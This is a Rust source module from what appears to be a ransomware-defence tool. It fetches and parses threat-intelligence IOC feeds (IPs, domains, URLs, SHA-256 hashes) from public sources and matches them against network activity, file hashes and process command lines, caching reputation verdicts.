//! 云端威胁情报 / Cloud threat intelligence
//!
//! 两类能力：
//! 1. 多源 IOC 订阅：内置 MalwareBazaar / ThreatFox / URLhaus / TweetFeed / ThreatFeeds.io，
//!    并支持自定义 HTTP(S) / `file://` / 本地路径订阅源；解析 IP、域名、URL 与 SHA-256，
//!    持久化到 `intel.json`，供网络、进程与命令行规则离线匹配；
//! 2. 在线信誉查询：配置 VirusTotal / AbuseIPDB API Key 后，对可疑外联 IP 与危险进程
//!    哈希做信誉查询，结果带 TTL 缓存并落盘，命中恶意时产生告警

use std::collections::{HashMap, HashSet, VecDeque};
use std::net::IpAddr;
use std::path::{Path, PathBuf};
use std::sync::{Arc, Mutex, OnceLock};

use serde::{Deserialize, Serialize};

use crate::config::{config_dir, write_atomic};
use crate::core::http;
use crate::core::respond::guard;
use crate::core::util::file::sha256_file;
use crate::core::util::text::truncate;
use crate::model::*;

/// 在线信誉查询结果缓存有效期（秒）
pub const VERDICT_TTL_SECS: i64 = 12 * 3600;
/// 单个查询失败后的冷却时间（秒），避免每轮检测重复请求
const ATTEMPT_COOLDOWN_SECS: i64 = 600;
const MAX_IOC: usize = 50_000;
const MAX_URL_IOC: usize = 20_000;
const MAX_VERDICTS: usize = 2_000;
const MAX_CACHED_HASHES: usize = 1_024;
const MAX_IPS_PER_ROUND: usize = 5;
const MAX_HASHES_PER_ROUND: usize = 2;
const MAX_FEED_BYTES: usize = 16 * 1024 * 1024;
const MAX_SUBFEED_BYTES: usize = 2 * 1024 * 1024;
const MAX_THREATFEEDS_SOURCES: usize = 40;
const THREATFEEDS_WORKERS: usize = 6;
const THREATFEEDS_PAGE: &str = "https://threatfeeds.io/";
const TWEETFEED_TODAY: &str = "https://tweetfeed.live/feeds/today.csv";
const ABUSECH_AUTH_HELP: &str = "https://auth.abuse.ch/";

/// 在线信誉查询结果
#[derive(Clone, Debug, Default, Serialize, Deserialize, PartialEq)]
#[serde(default)]
pub struct CachedVerdict {
    pub target: String,
    pub malicious: bool,
    pub score: u8,
    pub source: String,
    pub detail: String,
    pub checked_at: i64,
}

/// 单个情报源的最近一次同步结果（供界面展示）
#[derive(Clone, Debug, Default, Serialize, Deserialize, PartialEq)]
#[serde(default)]
pub struct SourceStatus {
    pub name: String,
    pub status: String,
    pub count: usize,
    pub detail: String,
    pub updated_at: String,
    /// 聚合源的子源明细（如 ThreatFeeds.io 下每个免费源的成功/失败与原因）
    #[serde(default)]
    pub children: Vec<SourceStatus>,
}

/// 威胁情报存储（持久化到 intel.json）
#[derive(Clone, Debug, Default, Serialize, Deserialize)]
#[serde(default)]
pub struct IntelStore {
    pub updated_at: String,
    pub source: String,
    pub ips: HashSet<String>,
    pub domains: HashSet<String>,
    pub urls: HashSet<String>,
    pub sha256: HashSet<String>,
    pub verdicts: HashMap<String, CachedVerdict>,
    pub sources: Vec<SourceStatus>,
}

/// 判断 IP 是否为可路由公网地址 / Whether an IP is public and eligible for IOC matching
pub(crate) fn is_public_ip(addr: &IpAddr) -> bool {
    match addr {
        IpAddr::V4(v4) => {
            !(v4.is_private()
                || v4.is_loopback()
                || v4.is_link_local()
                || v4.is_broadcast()
                || v4.is_unspecified()
                || v4.is_multicast())
        }
        IpAddr::V6(v6) => {
            let seg = v6.segments();
            let unique_local = (seg[0] & 0xfe00) == 0xfc00;
            let link_local = (seg[0] & 0xffc0) == 0xfe80;
            !(v6.is_loopback()
                || v6.is_unspecified()
                || v6.is_multicast()
                || unique_local
                || link_local)
        }
    }
}

impl IntelStore {
    pub fn summary(&self) -> String {
        let updated = if self.updated_at.is_empty() {
            "-".to_string()
        } else {
            self.updated_at.clone()
        };
        format!(
            "IOC {} IP / {} 域名 / {} URL / {} 哈希 · 缓存 {} 条 · 更新 {}",
            self.ips.len(),
            self.domains.len(),
            self.urls.len(),
            self.sha256.len(),
            self.verdicts.len(),
            updated
        )
    }

    /// 判断 IP 是否命中情报：先查订阅 IOC，再查未过期的在线信誉缓存
    pub fn is_bad_ip(&self, ip: &str) -> Option<String> {
        let ip_norm = guard::validate_ip(ip).unwrap_or_else(|_| ip.trim().to_string());
        // 私网 / 回环 / 链路本地地址不参与威胁情报命中，避免共享内网与本地服务误报
        if let Ok(addr) = ip_norm.parse::<IpAddr>() {
            if !is_public_ip(&addr) {
                return None;
            }
        }
        if self.ips.contains(&ip_norm) {
            return Some("命中 IOC 订阅 IP 列表".to_string());
        }
        self.verdict_for(&verdict_key("ip", &ip_norm))
            .filter(|v| v.malicious)
            .map(|v| format!("{} 判定恶意（score={}）: {}", v.source, v.score, v.detail))
    }

    /// 判断文件哈希是否命中情报：先查订阅 IOC，再查未过期的在线信誉缓存
    pub fn is_bad_hash(&self, hash: &str) -> Option<String> {
        let h = hash.trim().to_ascii_lowercase();
        if self.sha256.contains(&h) {
            return Some("命中 IOC 订阅哈希列表".to_string());
        }
        self.verdict_for(&verdict_key("sha256", &h))
            .filter(|v| v.malicious)
            .map(|v| format!("{} 判定恶意（score={}）: {}", v.source, v.score, v.detail))
    }

    /// 判断主机名/域名是否命中情报（支持子域名后缀匹配）
    pub fn is_bad_domain(&self, host: &str) -> Option<String> {
        let host = host.trim().trim_end_matches('.').to_ascii_lowercase();
        let host = host.strip_prefix("www.").unwrap_or(&host).to_string();
        if host.is_empty() {
            return None;
        }
        if host.parse::<IpAddr>().is_ok() {
            return self.is_bad_ip(&host).map(|r| format!("{}（{}）", r, host));
        }
        let mut cur = host.as_str();
        loop {
            if self.domains.contains(cur) {
                return Some(format!("命中 IOC 订阅域名列表: {cur}"));
            }
            match cur.split_once('.') {
                Some((_, rest)) if rest.contains('.') => cur = rest,
                _ => break,
            }
        }
        None
    }

    /// 判断完整 URL 是否命中情报（同时校验其主机）
    pub fn is_bad_url(&self, raw: &str) -> Option<String> {
        let url = normalize_url_text(raw)?;
        if self.urls.contains(&url) {
            return Some(format!("命中 IOC 订阅 URL 列表: {}", truncate(&url, 120)));
        }
        let host = url_host(&url)?;
        if let Some(r) = self.is_bad_domain(&host) {
            return Some(r);
        }
        if let Ok(ip) = host.parse::<IpAddr>() {
            if let Some(r) = self.is_bad_ip(&ip.to_string()) {
                return Some(r);
            }
        }
        None
    }

    /// 扫描进程命令行等文本中的 URL / 域名 / IP，返回命中的情报原因
    pub fn match_text(&self, text: &str) -> Option<String> {
        if text.is_empty() {
            return None;
        }
        let lower = text.to_ascii_lowercase();
        for token in lower.split(|c: char| {
            c.is_whitespace()
                || matches!(
                    c,
                    '"' | '\'' | '<' | '>' | '=' | ',' | ';' | '|' | '&' | '(' | ')' | '[' | ']'
                        | '{' | '}' | '^' | '`'
                )
        }) {
            let token = token.trim_matches(|c: char| {
                matches!(c, '.' | ':' | '/' | '\\' | '-' | '_' | '*')
            });
            if token.is_empty() || token.len() < 4 {
                continue;
            }
            if let Some(u) = normalize_url_text(token) {
                if let Some(r) = self.is_bad_url(&u) {
                    return Some(r);
                }
                continue;
            }
            let host = token.split('/').next().unwrap_or(token);
            let host = host.split(':').next().unwrap_or(host);
            if let Some(r) = self.is_bad_domain(host) {
                return Some(r);
            }
            if let Ok(ip) = host.parse::<IpAddr>() {
                if let Some(r) = self.is_bad_ip(&ip.to_string()) {
                    return Some(r);
                }
            }
        }
        None
    }

    /// 读取未过期的信誉缓存
    pub fn verdict_for(&self, key: &str) -> Option<&CachedVerdict> {
        let v = self.verdicts.get(key)?;
        let now = chrono::Local::now().timestamp();
        if now - v.checked_at <= VERDICT_TTL_SECS {
            Some(v)
        } else {
            None
        }
    }

    /// 写入信誉缓存（按 key 覆盖，超容量时淘汰最旧记录）
    pub fn cache_verdict(&mut self, key: String, verdict: CachedVerdict) {
        if self.verdicts.len() >= MAX_VERDICTS && !self.verdicts.contains_key(&key) {
            if let Some(oldest) = self
                .verdicts
                .iter()
                .min_by_key(|(_, v)| v.checked_at)
                .map(|(k, _)| k.clone())
            {
                self.verdicts.remove(&oldest);
            }
        }
        self.verdicts.insert(key, verdict);
    }

    pub fn replace_iocs(&mut self, ips: Vec<String>, sha256: Vec<String>, source: &str) {
        self.ips = ips.into_iter().collect();
        self.sha256 = sha256.into_iter().collect();
        self.source = source.to_string();
        self.updated_at = now_text();
    }

    /// 用新同步的 IOC 与来源状态覆盖当前情报（保留查询缓存）
    pub fn replace_all(
        &mut self,
        ind: Indicators,
        sources: Vec<SourceStatus>,
        source_label: &str,
    ) {
        self.ips = ind.ips;
        self.domains = ind.domains;
        self.urls = ind.urls;
        self.sha256 = ind.sha256;
        self.sources = sources;
        self.source = source_label.to_string();
        self.updated_at = now_text();
    }
}

fn now_text() -> String {
    chrono::Local::now().format("%Y-%m-%d %H:%M:%S").to_string()
}

fn verdict_key(kind: &str, value: &str) -> String {
    format!("{kind}:{value}")
}

/// 情报持久化文件路径（支持 RANSOM_GUARD_INTEL_PATH 覆盖，便于测试与离线部署）
pub fn store_path() -> PathBuf {
    std::env::var_os("RANSOM_GUARD_INTEL_PATH")
        .map(PathBuf::from)
        .unwrap_or_else(|| config_dir().join("intel.json"))
}

pub fn load_from(path: &Path) -> IntelStore {
    std::fs::read_to_string(path)
        .ok()
        .and_then(|text| serde_json::from_str(&text).ok())
        .unwrap_or_default()
}

pub fn save_to(path: &Path, store: &IntelStore) -> Result<(), String> {
    let text = serde_json::to_string_pretty(store)
        .map_err(|e| format!("序列化威胁情报失败: {e}"))?;
    write_atomic(path, text.as_bytes())
}

pub fn load_store() -> IntelStore {
    load_from(&store_path())
}

pub fn save_store(store: &IntelStore) -> Result<(), String> {
    save_to(&store_path(), store)
}

/// 解析得到的一批 IOC
#[derive(Clone, Debug, Default)]
pub struct Indicators {
    pub ips: HashSet<String>,
    pub domains: HashSet<String>,
    pub urls: HashSet<String>,
    pub sha256: HashSet<String>,
}

impl Indicators {
    pub fn len(&self) -> usize {
        self.ips.len() + self.domains.len() + self.urls.len() + self.sha256.len()
    }

    pub fn is_empty(&self) -> bool {
        self.len() == 0
    }

    fn merge_capped(&mut self, other: Indicators) {
        for ip in other.ips {
            if self.ips.len() < MAX_IOC {
                self.ips.insert(ip);
            }
        }
        for d in other.domains {
            if self.domains.len() < MAX_IOC {
                self.domains.insert(d);
            }
        }
        for u in other.urls {
            if self.urls.len() < MAX_URL_IOC {
                self.urls.insert(u);
            }
        }
        for h in other.sha256 {
            if self.sha256.len() < MAX_IOC {
                self.sha256.insert(h);
            }
        }
    }

    fn add_ip(&mut self, raw: &str) {
        let token = raw.trim().trim_matches(|c| c == '"' || c == '\'' || c == '[' || c == ']');
        let token = strip_port(token);
        if let Ok(ip) = guard::validate_ip(token) {
            if is_external_ip(&ip) && self.ips.len() < MAX_IOC {
                self.ips.insert(ip);
            }
        }
    }

    fn add_domain(&mut self, raw: &str) {
        if let Some(d) = normalize_domain(strip_port(raw)) {
            if self.domains.len() < MAX_IOC {
                self.domains.insert(d);
            }
        }
    }

    fn add_hash(&mut self, raw: &str) {
        let h = raw.trim().trim_matches(|c| c == '"' || c == '\'').to_ascii_lowercase();
        if is_sha256(&h) && self.sha256.len() < MAX_IOC {
            self.sha256.insert(h);
        }
    }

    fn add_url(&mut self, raw: &str) {
        let Some(url) = normalize_url_text(raw) else {
            return;
        };
        let Some(host) = url_host(&url) else {
            return;
        };
        if let Ok(ip) = host.parse::<IpAddr>() {
            if self.ips.len() < MAX_IOC && is_external_ip(&host) {
                self.ips.insert(ip.to_string());
            }
        } else if let Some(d) = normalize_domain(&host) {
            if self.domains.len() < MAX_IOC {
                self.domains.insert(d);
            }
        } else {
            return;
        }
        if url.len() <= 512 && self.urls.len() < MAX_URL_IOC {
            self.urls.insert(url);
        }
    }
}

fn is_sha256(token: &str) -> bool {
    token.len() == 64 && token.bytes().all(|b| b.is_ascii_hexdigit())
}

fn strip_port(raw: &str) -> &str {
    let t = raw.trim();
    if let Some(rest) = t.strip_prefix('[') {
        if let Some((host, _)) = rest.split_once(']') {
            return host;
        }
    }
    if t.matches(':').count() == 1 {
        if let Some((host, port)) = t.rsplit_once(':') {
            if !port.is_empty() && port.bytes().all(|b| b.is_ascii_digit()) {
                return host;
            }
        }
    }
    t
}

fn url_host(url: &str) -> Option<String> {
    let rest = url
        .strip_prefix("http://")
        .or_else(|| url.strip_prefix("https://"))
        .or_else(|| url.strip_prefix("HTTP://"))
        .or_else(|| url.strip_prefix("HTTPS://"))?;
    let authority = rest
        .split(|c: char| matches!(c, '/' | '?' | '#'))
        .next()
        .unwrap_or("");
    if authority.is_empty() {
        return None;
    }
    let authority = authority.rsplit('@').next().unwrap_or(authority);
    let host = strip_port(authority).trim_end_matches('.').to_ascii_lowercase();
    if host.is_empty() {
        None
    } else {
        Some(host)
    }
}

fn normalize_url_text(raw: &str) -> Option<String> {
    let s = raw.trim().trim_matches(|c| c == '"' || c == '\'');
    let s = s.trim_end_matches(|c: char| matches!(c, ')' | '>' | ',' | ';' | '.'));
    let lower = s.to_ascii_lowercase();
    if !(lower.starts_with("http://") || lower.starts_with("https://")) || lower.len() > 512 {
        return None;
    }
    url_host(&lower)?;
    Some(lower)
}

fn normalize_domain(raw: &str) -> Option<String> {
    let t = raw
        .trim()
        .trim_matches(|c: char| {
            matches!(c, '"' | '\'' | '(' | ')' | ',' | ';' | '<' | '>' | '[' | ']')
        })
        .trim_end_matches('.');
    if t.is_empty() || t.contains('/') || t.contains('@') || t.contains(' ') {
        return None;
    }
    let lower = t.to_ascii_lowercase();
    let lower = lower.strip_prefix("www.").unwrap_or(&lower).to_string();
    if lower.len() < 4 || lower.len() > 253 || lower.parse::<IpAddr>().is_ok() {
        return None;
    }
    let labels: Vec<&str> = lower.split('.').collect();
    if labels.len() < 2 {
        return None;
    }
    for l in &labels {
        if l.is_empty() || l.len() > 63 {
            return None;
        }
        if !l.chars().all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_') {
            return None;
        }
        if l.starts_with('-') || l.ends_with('-') {
            return None;
        }
    }
    let tld = *labels.last()?;
    if tld.len() < 2 || !tld.chars().all(|c| c.is_ascii_alphabetic()) {
        return None;
    }
    const FILE_EXTS: &[&str] = &[
        "exe", "dll", "sys", "bin", "dat", "tmp", "log", "txt", "pdf", "doc", "docx", "xls",
        "xlsx", "ppt", "pptx", "jpg", "jpeg", "png", "gif", "rar", "7z", "gz", "tar", "csv",
        "json", "xml", "html", "htm", "js", "css", "php", "asp", "aspx", "jsp", "sh", "bat",
        "cmd", "ps1", "vbs", "scr", "lnk", "ini", "cfg", "conf", "yaml", "yml", "md", "locked",
        "enc", "encrypted", "bin",
    ];
    if FILE_EXTS.contains(&tld) {
        return None;
    }
    Some(lower)
}

fn classify_token(raw: &str, ind: &mut Indicators) {
    let token = raw
        .trim()
        .trim_matches(|c: char| {
            matches!(
                c,
                '"' | '\'' | '(' | ')' | '<' | '>' | ',' | ';' | '[' | ']' | '{' | '}'
            )
        })
        .trim_end_matches('.');
    if token.len() < 4 {
        return;
    }
    if token.starts_with("http://") || token.starts_with("https://") {
        ind.add_url(token);
        return;
    }
    if is_sha256(token) {
        ind.add_hash(token);
        return;
    }
    if let Ok(ip) = guard::validate_ip(strip_port(token)) {
        if is_external_ip(&ip) {
            ind.ips.insert(ip);
        }
        return;
    }
    if let Some(d) = normalize_domain(strip_port(token)) {
        if ind.domains.len() < MAX_IOC {
            ind.domains.insert(d);
        }
    }
}

fn classify_typed(raw: &str, kind: Option<&str>, ind: &mut Indicators) {
    let k = kind.unwrap_or("").trim().to_ascii_lowercase();
    match k.as_str() {
        "ip" | "ipv4" | "ipv6" | "ip:port" | "ip_address" | "ipaddress" => ind.add_ip(raw),
        "domain" | "hostname" | "host" | "fqdn" => ind.add_domain(raw),
        "url" | "uri" => ind.add_url(raw),
        "sha256" | "sha256_hash" | "hash" | "file_hash" => ind.add_hash(raw),
        "md5" | "md5_hash" | "sha1" | "sha1_hash" | "email" => {}
        _ => classify_token(raw, ind),
    }
}

fn collect_json(v: &serde_json::Value, ind: &mut Indicators) {
    match v {
        serde_json::Value::Array(items) => {
            for item in items {
                collect_json(item, ind);
            }
        }
        serde_json::Value::String(s) => classify_token(s, ind),
        serde_json::Value::Object(map) => {
            let kind = map
                .get("ioc_type")
                .or_else(|| map.get("type"))
                .or_else(|| map.get("indicator_type"))
                .and_then(|x| x.as_str())
                .map(|s| s.to_ascii_lowercase());
            if let Some(s) = map.get("url").and_then(|x| x.as_str()) {
                ind.add_url(s);
            }
            if let Some(s) = map
                .get("domain")
                .or_else(|| map.get("hostname"))
                .or_else(|| map.get("host"))
                .and_then(|x| x.as_str())
            {
                ind.add_domain(s);
            }
            if let Some(s) = map
                .get("ip")
                .or_else(|| map.get("ip_address"))
                .or_else(|| map.get("ipv4"))
                .or_else(|| map.get("ipv6"))
                .and_then(|x| x.as_str())
            {
                ind.add_ip(s);
            }
            if let Some(s) = map
                .get("sha256")
                .or_else(|| map.get("sha256_hash"))
                .or_else(|| map.get("hash"))
                .and_then(|x| x.as_str())
            {
                ind.add_hash(s);
            }
            if let Some(s) = map
                .get("ioc_value")
                .or_else(|| map.get("ioc"))
                .or_else(|| map.get("value"))
                .or_else(|| map.get("indicator"))
                .or_else(|| map.get("target"))
                .and_then(|x| x.as_str())
            {
                classify_typed(s, kind.as_deref(), ind);
            }
            for key in [
                "data",
                "items",
                "records",
                "results",
                "iocs",
                "indicators",
                "urls",
                "domains",
                "hosts",
                "ips",
                "hashes",
                "sha256",
                "sha256_hashes",
                "payloads",
            ] {
                if let Some(child) = map.get(key) {
                    collect_json(child, ind);
                }
            }
        }
        _ => {}
    }
}

fn split_csv_line(line: &str) -> Vec<String> {
    let mut out = Vec::new();
    let mut cur = String::new();
    let mut in_q = false;
    let mut chars = line.chars().peekable();
    while let Some(c) = chars.next() {
        if in_q {
            if c == '"' {
                if chars.peek() == Some(&'"') {
                    cur.push('"');
                    chars.next();
                } else {
                    in_q = false;
                }
            } else {
                cur.push(c);
            }
        } else if c == '"' {
            in_q = true;
        } else if c == ',' {
            out.push(cur.trim().to_string());
            cur.clear();
        } else {
            cur.push(c);
        }
    }
    out.push(cur.trim().to_string());
    out
}

fn split_fields(line: &str) -> Vec<String> {
    if line.contains('\t') && line.matches('\t').count() >= line.matches(',').count() {
        line.split('\t').map(|s| s.trim().to_string()).collect()
    } else {
        split_csv_line(line)
    }
}

fn looks_like_header(cols: &[String]) -> bool {
    const CORE: &[&str] = &[
        "url",
        "urls",
        "domain",
        "host",
        "hostname",
        "ip",
        "ip_address",
        "ipaddress",
        "sha256",
        "sha256_hash",
        "ioc",
        "ioc_value",
        "value",
        "indicator",
        "target",
    ];
    const EXTRA: &[&str] = &[
        "id",
        "type",
        "ioc_type",
        "md5_hash",
        "sha1_hash",
        "dateadded",
        "first_seen_utc",
        "last_online",
        "url_status",
        "threat",
        "tags",
        "reporter",
        "file_name",
        "signature",
        "confidence_level",
        "reference",
        "urlhaus_link",
        "malware",
        "tags",
        "date",
        "user",
        "tweet",
    ];
    let mut core = 0usize;
    let mut total = 0usize;
    for c in cols {
        let name = c
            .trim()
            .trim_matches('"')
            .to_ascii_lowercase();
        if CORE.contains(&name.as_str()) {
            core += 1;
            total += 1;
        } else if EXTRA.contains(&name.as_str()) {
            total += 1;
        }
    }
    total >= 2 && core >= 1
}

fn looks_like_tweetfeed(line: &str) -> bool {
    let cols = split_csv_line(line);
    if cols.len() < 5 {
        return false;
    }
    let kind = cols[2].trim().to_ascii_lowercase();
    let known = matches!(
        kind.as_str(),
        "ip" | "domain" | "url" | "sha256" | "md5" | "email" | "cve"
    );
    if !known {
        return false;
    }
    let date = cols[0].trim();
    date.len() >= 10 && date.chars().next().map(|c| c.is_ascii_digit()).unwrap_or(false)
}

fn parse_csv_row(header: &[String], row: &[String], ind: &mut Indicators) {
    let mut ioc_kind: Option<String> = None;
    for (i, h) in header.iter().enumerate() {
        let h = h.trim().trim_matches('"').to_ascii_lowercase();
        if matches!(h.as_str(), "ioc_type" | "type" | "indicator_type") {
            if let Some(v) = row.get(i) {
                let v = v.trim().to_ascii_lowercase();
                if !v.is_empty() {
                    ioc_kind = Some(v);
                }
            }
        }
    }
    for (i, h) in header.iter().enumerate() {
        let Some(val) = row.get(i).map(|s| s.trim()).filter(|s| !s.is_empty()) else {
            continue;
        };
        let h = h.trim().trim_matches('"').to_ascii_lowercase();
        match h.as_str() {
            "url" | "urls" | "url_value" => ind.add_url(val),
            "domain" | "hostname" | "host" | "fqdn" => ind.add_domain(val),
            "ip" | "ip_address" | "ipv4" | "ipv6" | "ipaddress" => ind.add_ip(val),
            "sha256" | "sha256_hash" => ind.add_hash(val),
            "ioc_value" | "ioc" | "value" | "indicator" | "target" => {
                classify_typed(val, ioc_kind.as_deref(), ind)
            }
            _ => {}
        }
    }
}

/// 解析任意情报内容为 IP / 域名 / URL / SHA-256 集合
///
/// 支持 JSON（数组 / 对象 / Nested data）、带表头 CSV / TSV（ThreatFox、URLhaus、
/// MalwareBazaar、TweetFeed 等）、TweetFeed 无表头 CSV、hosts 文件与纯文本 IOC 列表
pub fn parse_indicators(text: &str) -> Indicators {
    let mut ind = Indicators::default();
    let trimmed = text.trim_start_matches('\u{feff}').trim();
    if trimmed.is_empty() {
        return ind;
    }
    if trimmed.starts_with('{') || trimmed.starts_with('[') {
        if let Ok(v) = serde_json::from_str::<serde_json::Value>(trimmed) {
            collect_json(&v, &mut ind);
            if !ind.is_empty() {
                return ind;
            }
        }
    }
    let lines: Vec<&str> = text.lines().collect();
    let mut header_cols: Option<Vec<String>> = None;
    let mut start_idx = 0usize;
    for (idx, line) in lines.iter().take(60).enumerate() {
        let l = line.trim();
        if l.is_empty() || l.starts_with('#') || l.starts_with("//") {
            continue;
        }
        if looks_like_tweetfeed(l) {
            break;
        }
        let cols = split_fields(l);
        if cols.len() >= 2 && looks_like_header(&cols) {
            header_cols = Some(cols.iter().map(|c| c.to_ascii_lowercase()).collect());
            start_idx = idx + 1;
        }
        break;
    }
    if let Some(header) = header_cols {
        for l in lines.iter().skip(start_idx) {
            let l = l.trim();
            if l.is_empty() || l.starts_with('#') {
                continue;
            }
            let row = split_fields(l);
            parse_csv_row(&header, &row, &mut ind);
        }
    } else {
        for line in lines {
            let l = line.trim();
            if l.is_empty() || l.starts_with('#') || l.starts_with("//") {
                continue;
            }
            if looks_like_tweetfeed(l) {
                let row = split_csv_line(l);
                if row.len() >= 4 {
                    classify_typed(&row[3], Some(&row[2]), &mut ind);
                }
                continue;
            }
            for token in l.split(|c: char| {
                c.is_whitespace()
                    || matches!(
                        c,
                        ',' | ';' | '"' | '\'' | '<' | '>' | '(' | ')' | '|' | '\\' | '#' | '`'
                    )
            }) {
                classify_token(token, &mut ind);
            }
        }
    }
    ind
}

/// 兼容旧接口：返回 (IP 列表, SHA-256 列表)
pub fn parse_feed(text: &str) -> Result<(Vec<String>, Vec<String>), String> {
    let trimmed = text.trim();
    if trimmed.is_empty() {
        return Err("订阅内容为空".into());
    }
    let ind = parse_indicators(trimmed);
    if ind.is_empty() {
        return Err("订阅内容未包含有效 IP / 域名 / URL / SHA-256 IOC".into());
    }
    let mut ips: Vec<String> = ind.ips.into_iter().collect();
    let mut hashes: Vec<String> = ind.sha256.into_iter().collect();
    ips.sort();
    hashes.sort();
    Ok((ips, hashes))
}

fn le_u16(b: &[u8], off: usize) -> Option<u16> {
    let s = b.get(off..off + 2)?;
    Some(u16::from_le_bytes([s[0], s[1]]))
}

fn le_u32(b: &[u8], off: usize) -> Option<u32> {
    let s = b.get(off..off + 4)?;
    Some(u32::from_le_bytes([s[0], s[1], s[2], s[3]]))
}

/// 从 ZIP 字节中提取首个 CSV / JSON / TXT 文本（支持 stored 与 deflate）
pub fn extract_zip_text(data: &[u8]) -> Result<String, String> {
    if data.len() < 22 || &data[0..2] != b"PK" {
        return Err("不是有效的 ZIP 文件".into());
    }
    let mut eocd = None;
    let start = data.len().saturating_sub(65_557);
    for i in (start..=data.len() - 4).rev() {
        if data[i..i + 4] == [0x50, 0x4b, 0x05, 0x06] {
            eocd = Some(i);
            break;
        }
    }
    let eocd = eocd.ok_or_else(|| "ZIP 缺少目录结束记录".to_string())?;
    let count = le_u16(data, eocd + 10).ok_or_else(|| "ZIP 目录记录损坏".to_string())? as usize;
    let mut off = le_u32(data, eocd + 16).ok_or_else(|| "ZIP 目录偏移损坏".to_string())? as usize;
    let mut chosen: Option<(usize, u16, usize, usize)> = None;
    for _ in 0..count {
        if le_u32(data, off) != Some(0x0201_4b50) {
            break;
        }
        let method = le_u16(data, off + 10).unwrap_or(0);
        let comp_size = le_u32(data, off + 20).unwrap_or(0) as usize;
        let name_len = le_u16(data, off + 28).unwrap_or(0) as usize;
        let extra_len = le_u16(data, off + 30).unwrap_or(0) as usize;
        let comment_len = le_u16(data, off + 32).unwrap_or(0) as usize;
        let local_off = le_u32(data, off + 42).unwrap_or(0) as usize;
        let name_bytes = data
            .get(off + 46..off + 46 + name_len)
            .unwrap_or(&[]);
        let name = String::from_utf8_lossy(name_bytes).to_ascii_lowercase();
        let wanted = name.ends_with(".csv")
            || name.ends_with(".json")
            || name.ends_with(".txt");
        if wanted && !name.ends_with('/') {
            chosen = Some((local_off, method, comp_size, name_len));
            if name.ends_with(".csv") {
                break;
            }
        }
        off = off + 46 + name_len + extra_len + comment_len;
    }
    let (local_off, method, comp_size, _) =
        chosen.ok_or_else(|| "ZIP 内未找到 CSV / JSON / TXT 文件".to_string())?;
    if le_u32(data, local_off) != Some(0x0403_4b50) {
        return Err("ZIP 本地文件头损坏".into());
    }
    let l_name = le_u16(data, local_off + 26).unwrap_or(0) as usize;
    let l_extra = le_u16(data, local_off + 28).unwrap_or(0) as usize;
    let data_start = local_off + 30 + l_name + l_extra;
    let raw = data
        .get(data_start..data_start + comp_size)
        .ok_or_else(|| "ZIP 数据截断".to_string())?;
    let bytes = match method {
        0 => raw.to_vec(),
        8 => {
            use std::io::Read;
            let mut out = Vec::new();
            flate2::read::DeflateDecoder::new(raw)
                .read_to_end(&mut out)
                .map_err(|e| format!("解压 ZIP 失败: {e}"))?;
            out
        }
        other => return Err(format!("不支持的 ZIP 压缩方式: {other}")),
    };
    Ok(String::from_utf8_lossy(&bytes).into_owned())
}

/// 解析 threatfeeds.io 页面内嵌的免费源目录（仅保留免费、最近拉取成功且非 STIX 源）
pub fn parse_threatfeeds_directory(html: &str) -> Vec<(String, String)> {
    let Some(pos) = html.find("var feeds = ") else {
        return Vec::new();
    };
    let rest = &html[pos + "var feeds = ".len()..];
    let bytes = rest.as_bytes();
    if bytes.first() != Some(&b'[') {
        return Vec::new();
    }
    let mut depth = 0i32;
    let mut in_str = false;
    let mut esc = false;
    let mut end = None;
    for (i, b) in bytes.iter().enumerate() {
        if in_str {
            if esc {
                esc = false;
            } else if *b == b'\\' {
                esc = true;
            } else if *b == b'"' {
                in_str = false;
            }
            continue;
        }
        match *b {
            b'"' => in_str = true,
            b'[' => depth += 1,
            b']' => {
                depth -= 1;
                if depth == 0 {
                    end = Some(i + 1);
                    break;
                }
            }
            _ => {}
        }
    }
    let Some(end) = end else {
        return Vec::new();
    };
    let Ok(v) = serde_json::from_str::<serde_json::Value>(&rest[..end]) else {
        return Vec::new();
    };
    let Some(items) = v.as_array() else {
        return Vec::new();
    };
    let mut out: Vec<(String, String)> = Vec::new();
    let mut seen: HashSet<String> = HashSet::new();
    for item in items {
        let pricing = item.get("pricing").and_then(|x| x.as_str()).unwrap_or("");
        if pricing != "free" {
            continue;
        }
        let code = item.get("lastcode").and_then(|x| x.as_u64()).unwrap_or(0);
        if code != 200 {
            continue;
        }
        let Some(url) = item.get("url").and_then(|x| x.as_str()).map(|s| s.trim()) else {
            continue;
        };
        if !(url.starts_with("http://") || url.starts_with("https://")) {
            continue;
        }
        if let Some(tags) = item.get("tags").and_then(|x| x.as_array()) {
            if tags.iter().any(|t| t.as_str() == Some("stix2")) {
                continue;
            }
        }
        if !is_safe_public_url(url) {
            continue;
        }
        if !seen.insert(url.to_string()) {
            continue;
        }
        let name = item
            .get("name")
            .and_then(|x| x.as_str())
            .unwrap_or("feed")
            .to_string();
        out.push((name, url.to_string()));
        if out.len() >= MAX_THREATFEEDS_SOURCES {
            break;
        }
    }
    out
}

fn is_safe_public_url(url: &str) -> bool {
    let Some(host) = url_host(url) else {
        return false;
    };
    if host == "localhost" || host.ends_with(".local") || host.ends_with(".internal") {
        return false;
    }
    if let Ok(addr) = host.parse::<IpAddr>() {
        return is_external_ip(&addr.to_string());
    }
    true
}

/// 读取任意订阅源原始字节（HTTP(S) 或 file:// / 本地绝对路径）
fn read_source_bytes(source: &str, max_bytes: usize) -> Result<Vec<u8>, String> {
    let src = source.trim();
    if src.starts_with("http://") || src.starts_with("https://") {
        let resp = http::get(src, &[], max_bytes)?;
        if !(200..300).contains(&resp.status) {
            return Err(format!(
                "订阅源返回 HTTP {}: {}",
                resp.status,
                truncate(&resp.text(), 160)
            ));
        }
        return Ok(resp.body);
    }
    let path = src.strip_prefix("file://").unwrap_or(src);
    let meta = std::fs::metadata(path)
        .map_err(|e| format!("读取本地订阅文件失败 {path}: {e}"))?;
    if meta.len() as usize > max_bytes {
        return Err(format!("本地订阅文件超过大小上限: {path}"));
    }
    std::fs::read(path).map_err(|e| format!("读取本地订阅文件失败 {path}: {e}"))
}

fn bytes_to_text(bytes: &[u8]) -> Result<String, String> {
    if bytes.len() >= 2 && bytes[0] == b'P' && bytes[1] == b'K' {
        return extract_zip_text(bytes);
    }
    Ok(String::from_utf8_lossy(bytes).into_owned())
}

fn parse_bytes(bytes: &[u8]) -> Result<Indicators, String> {
    let text = bytes_to_text(bytes)?;
    let ind = parse_indicators(&text);
    if ind.is_empty() {
        return Err("未解析到有效 IOC（IP / 域名 / URL / SHA-256）".into());
    }
    Ok(ind)
}

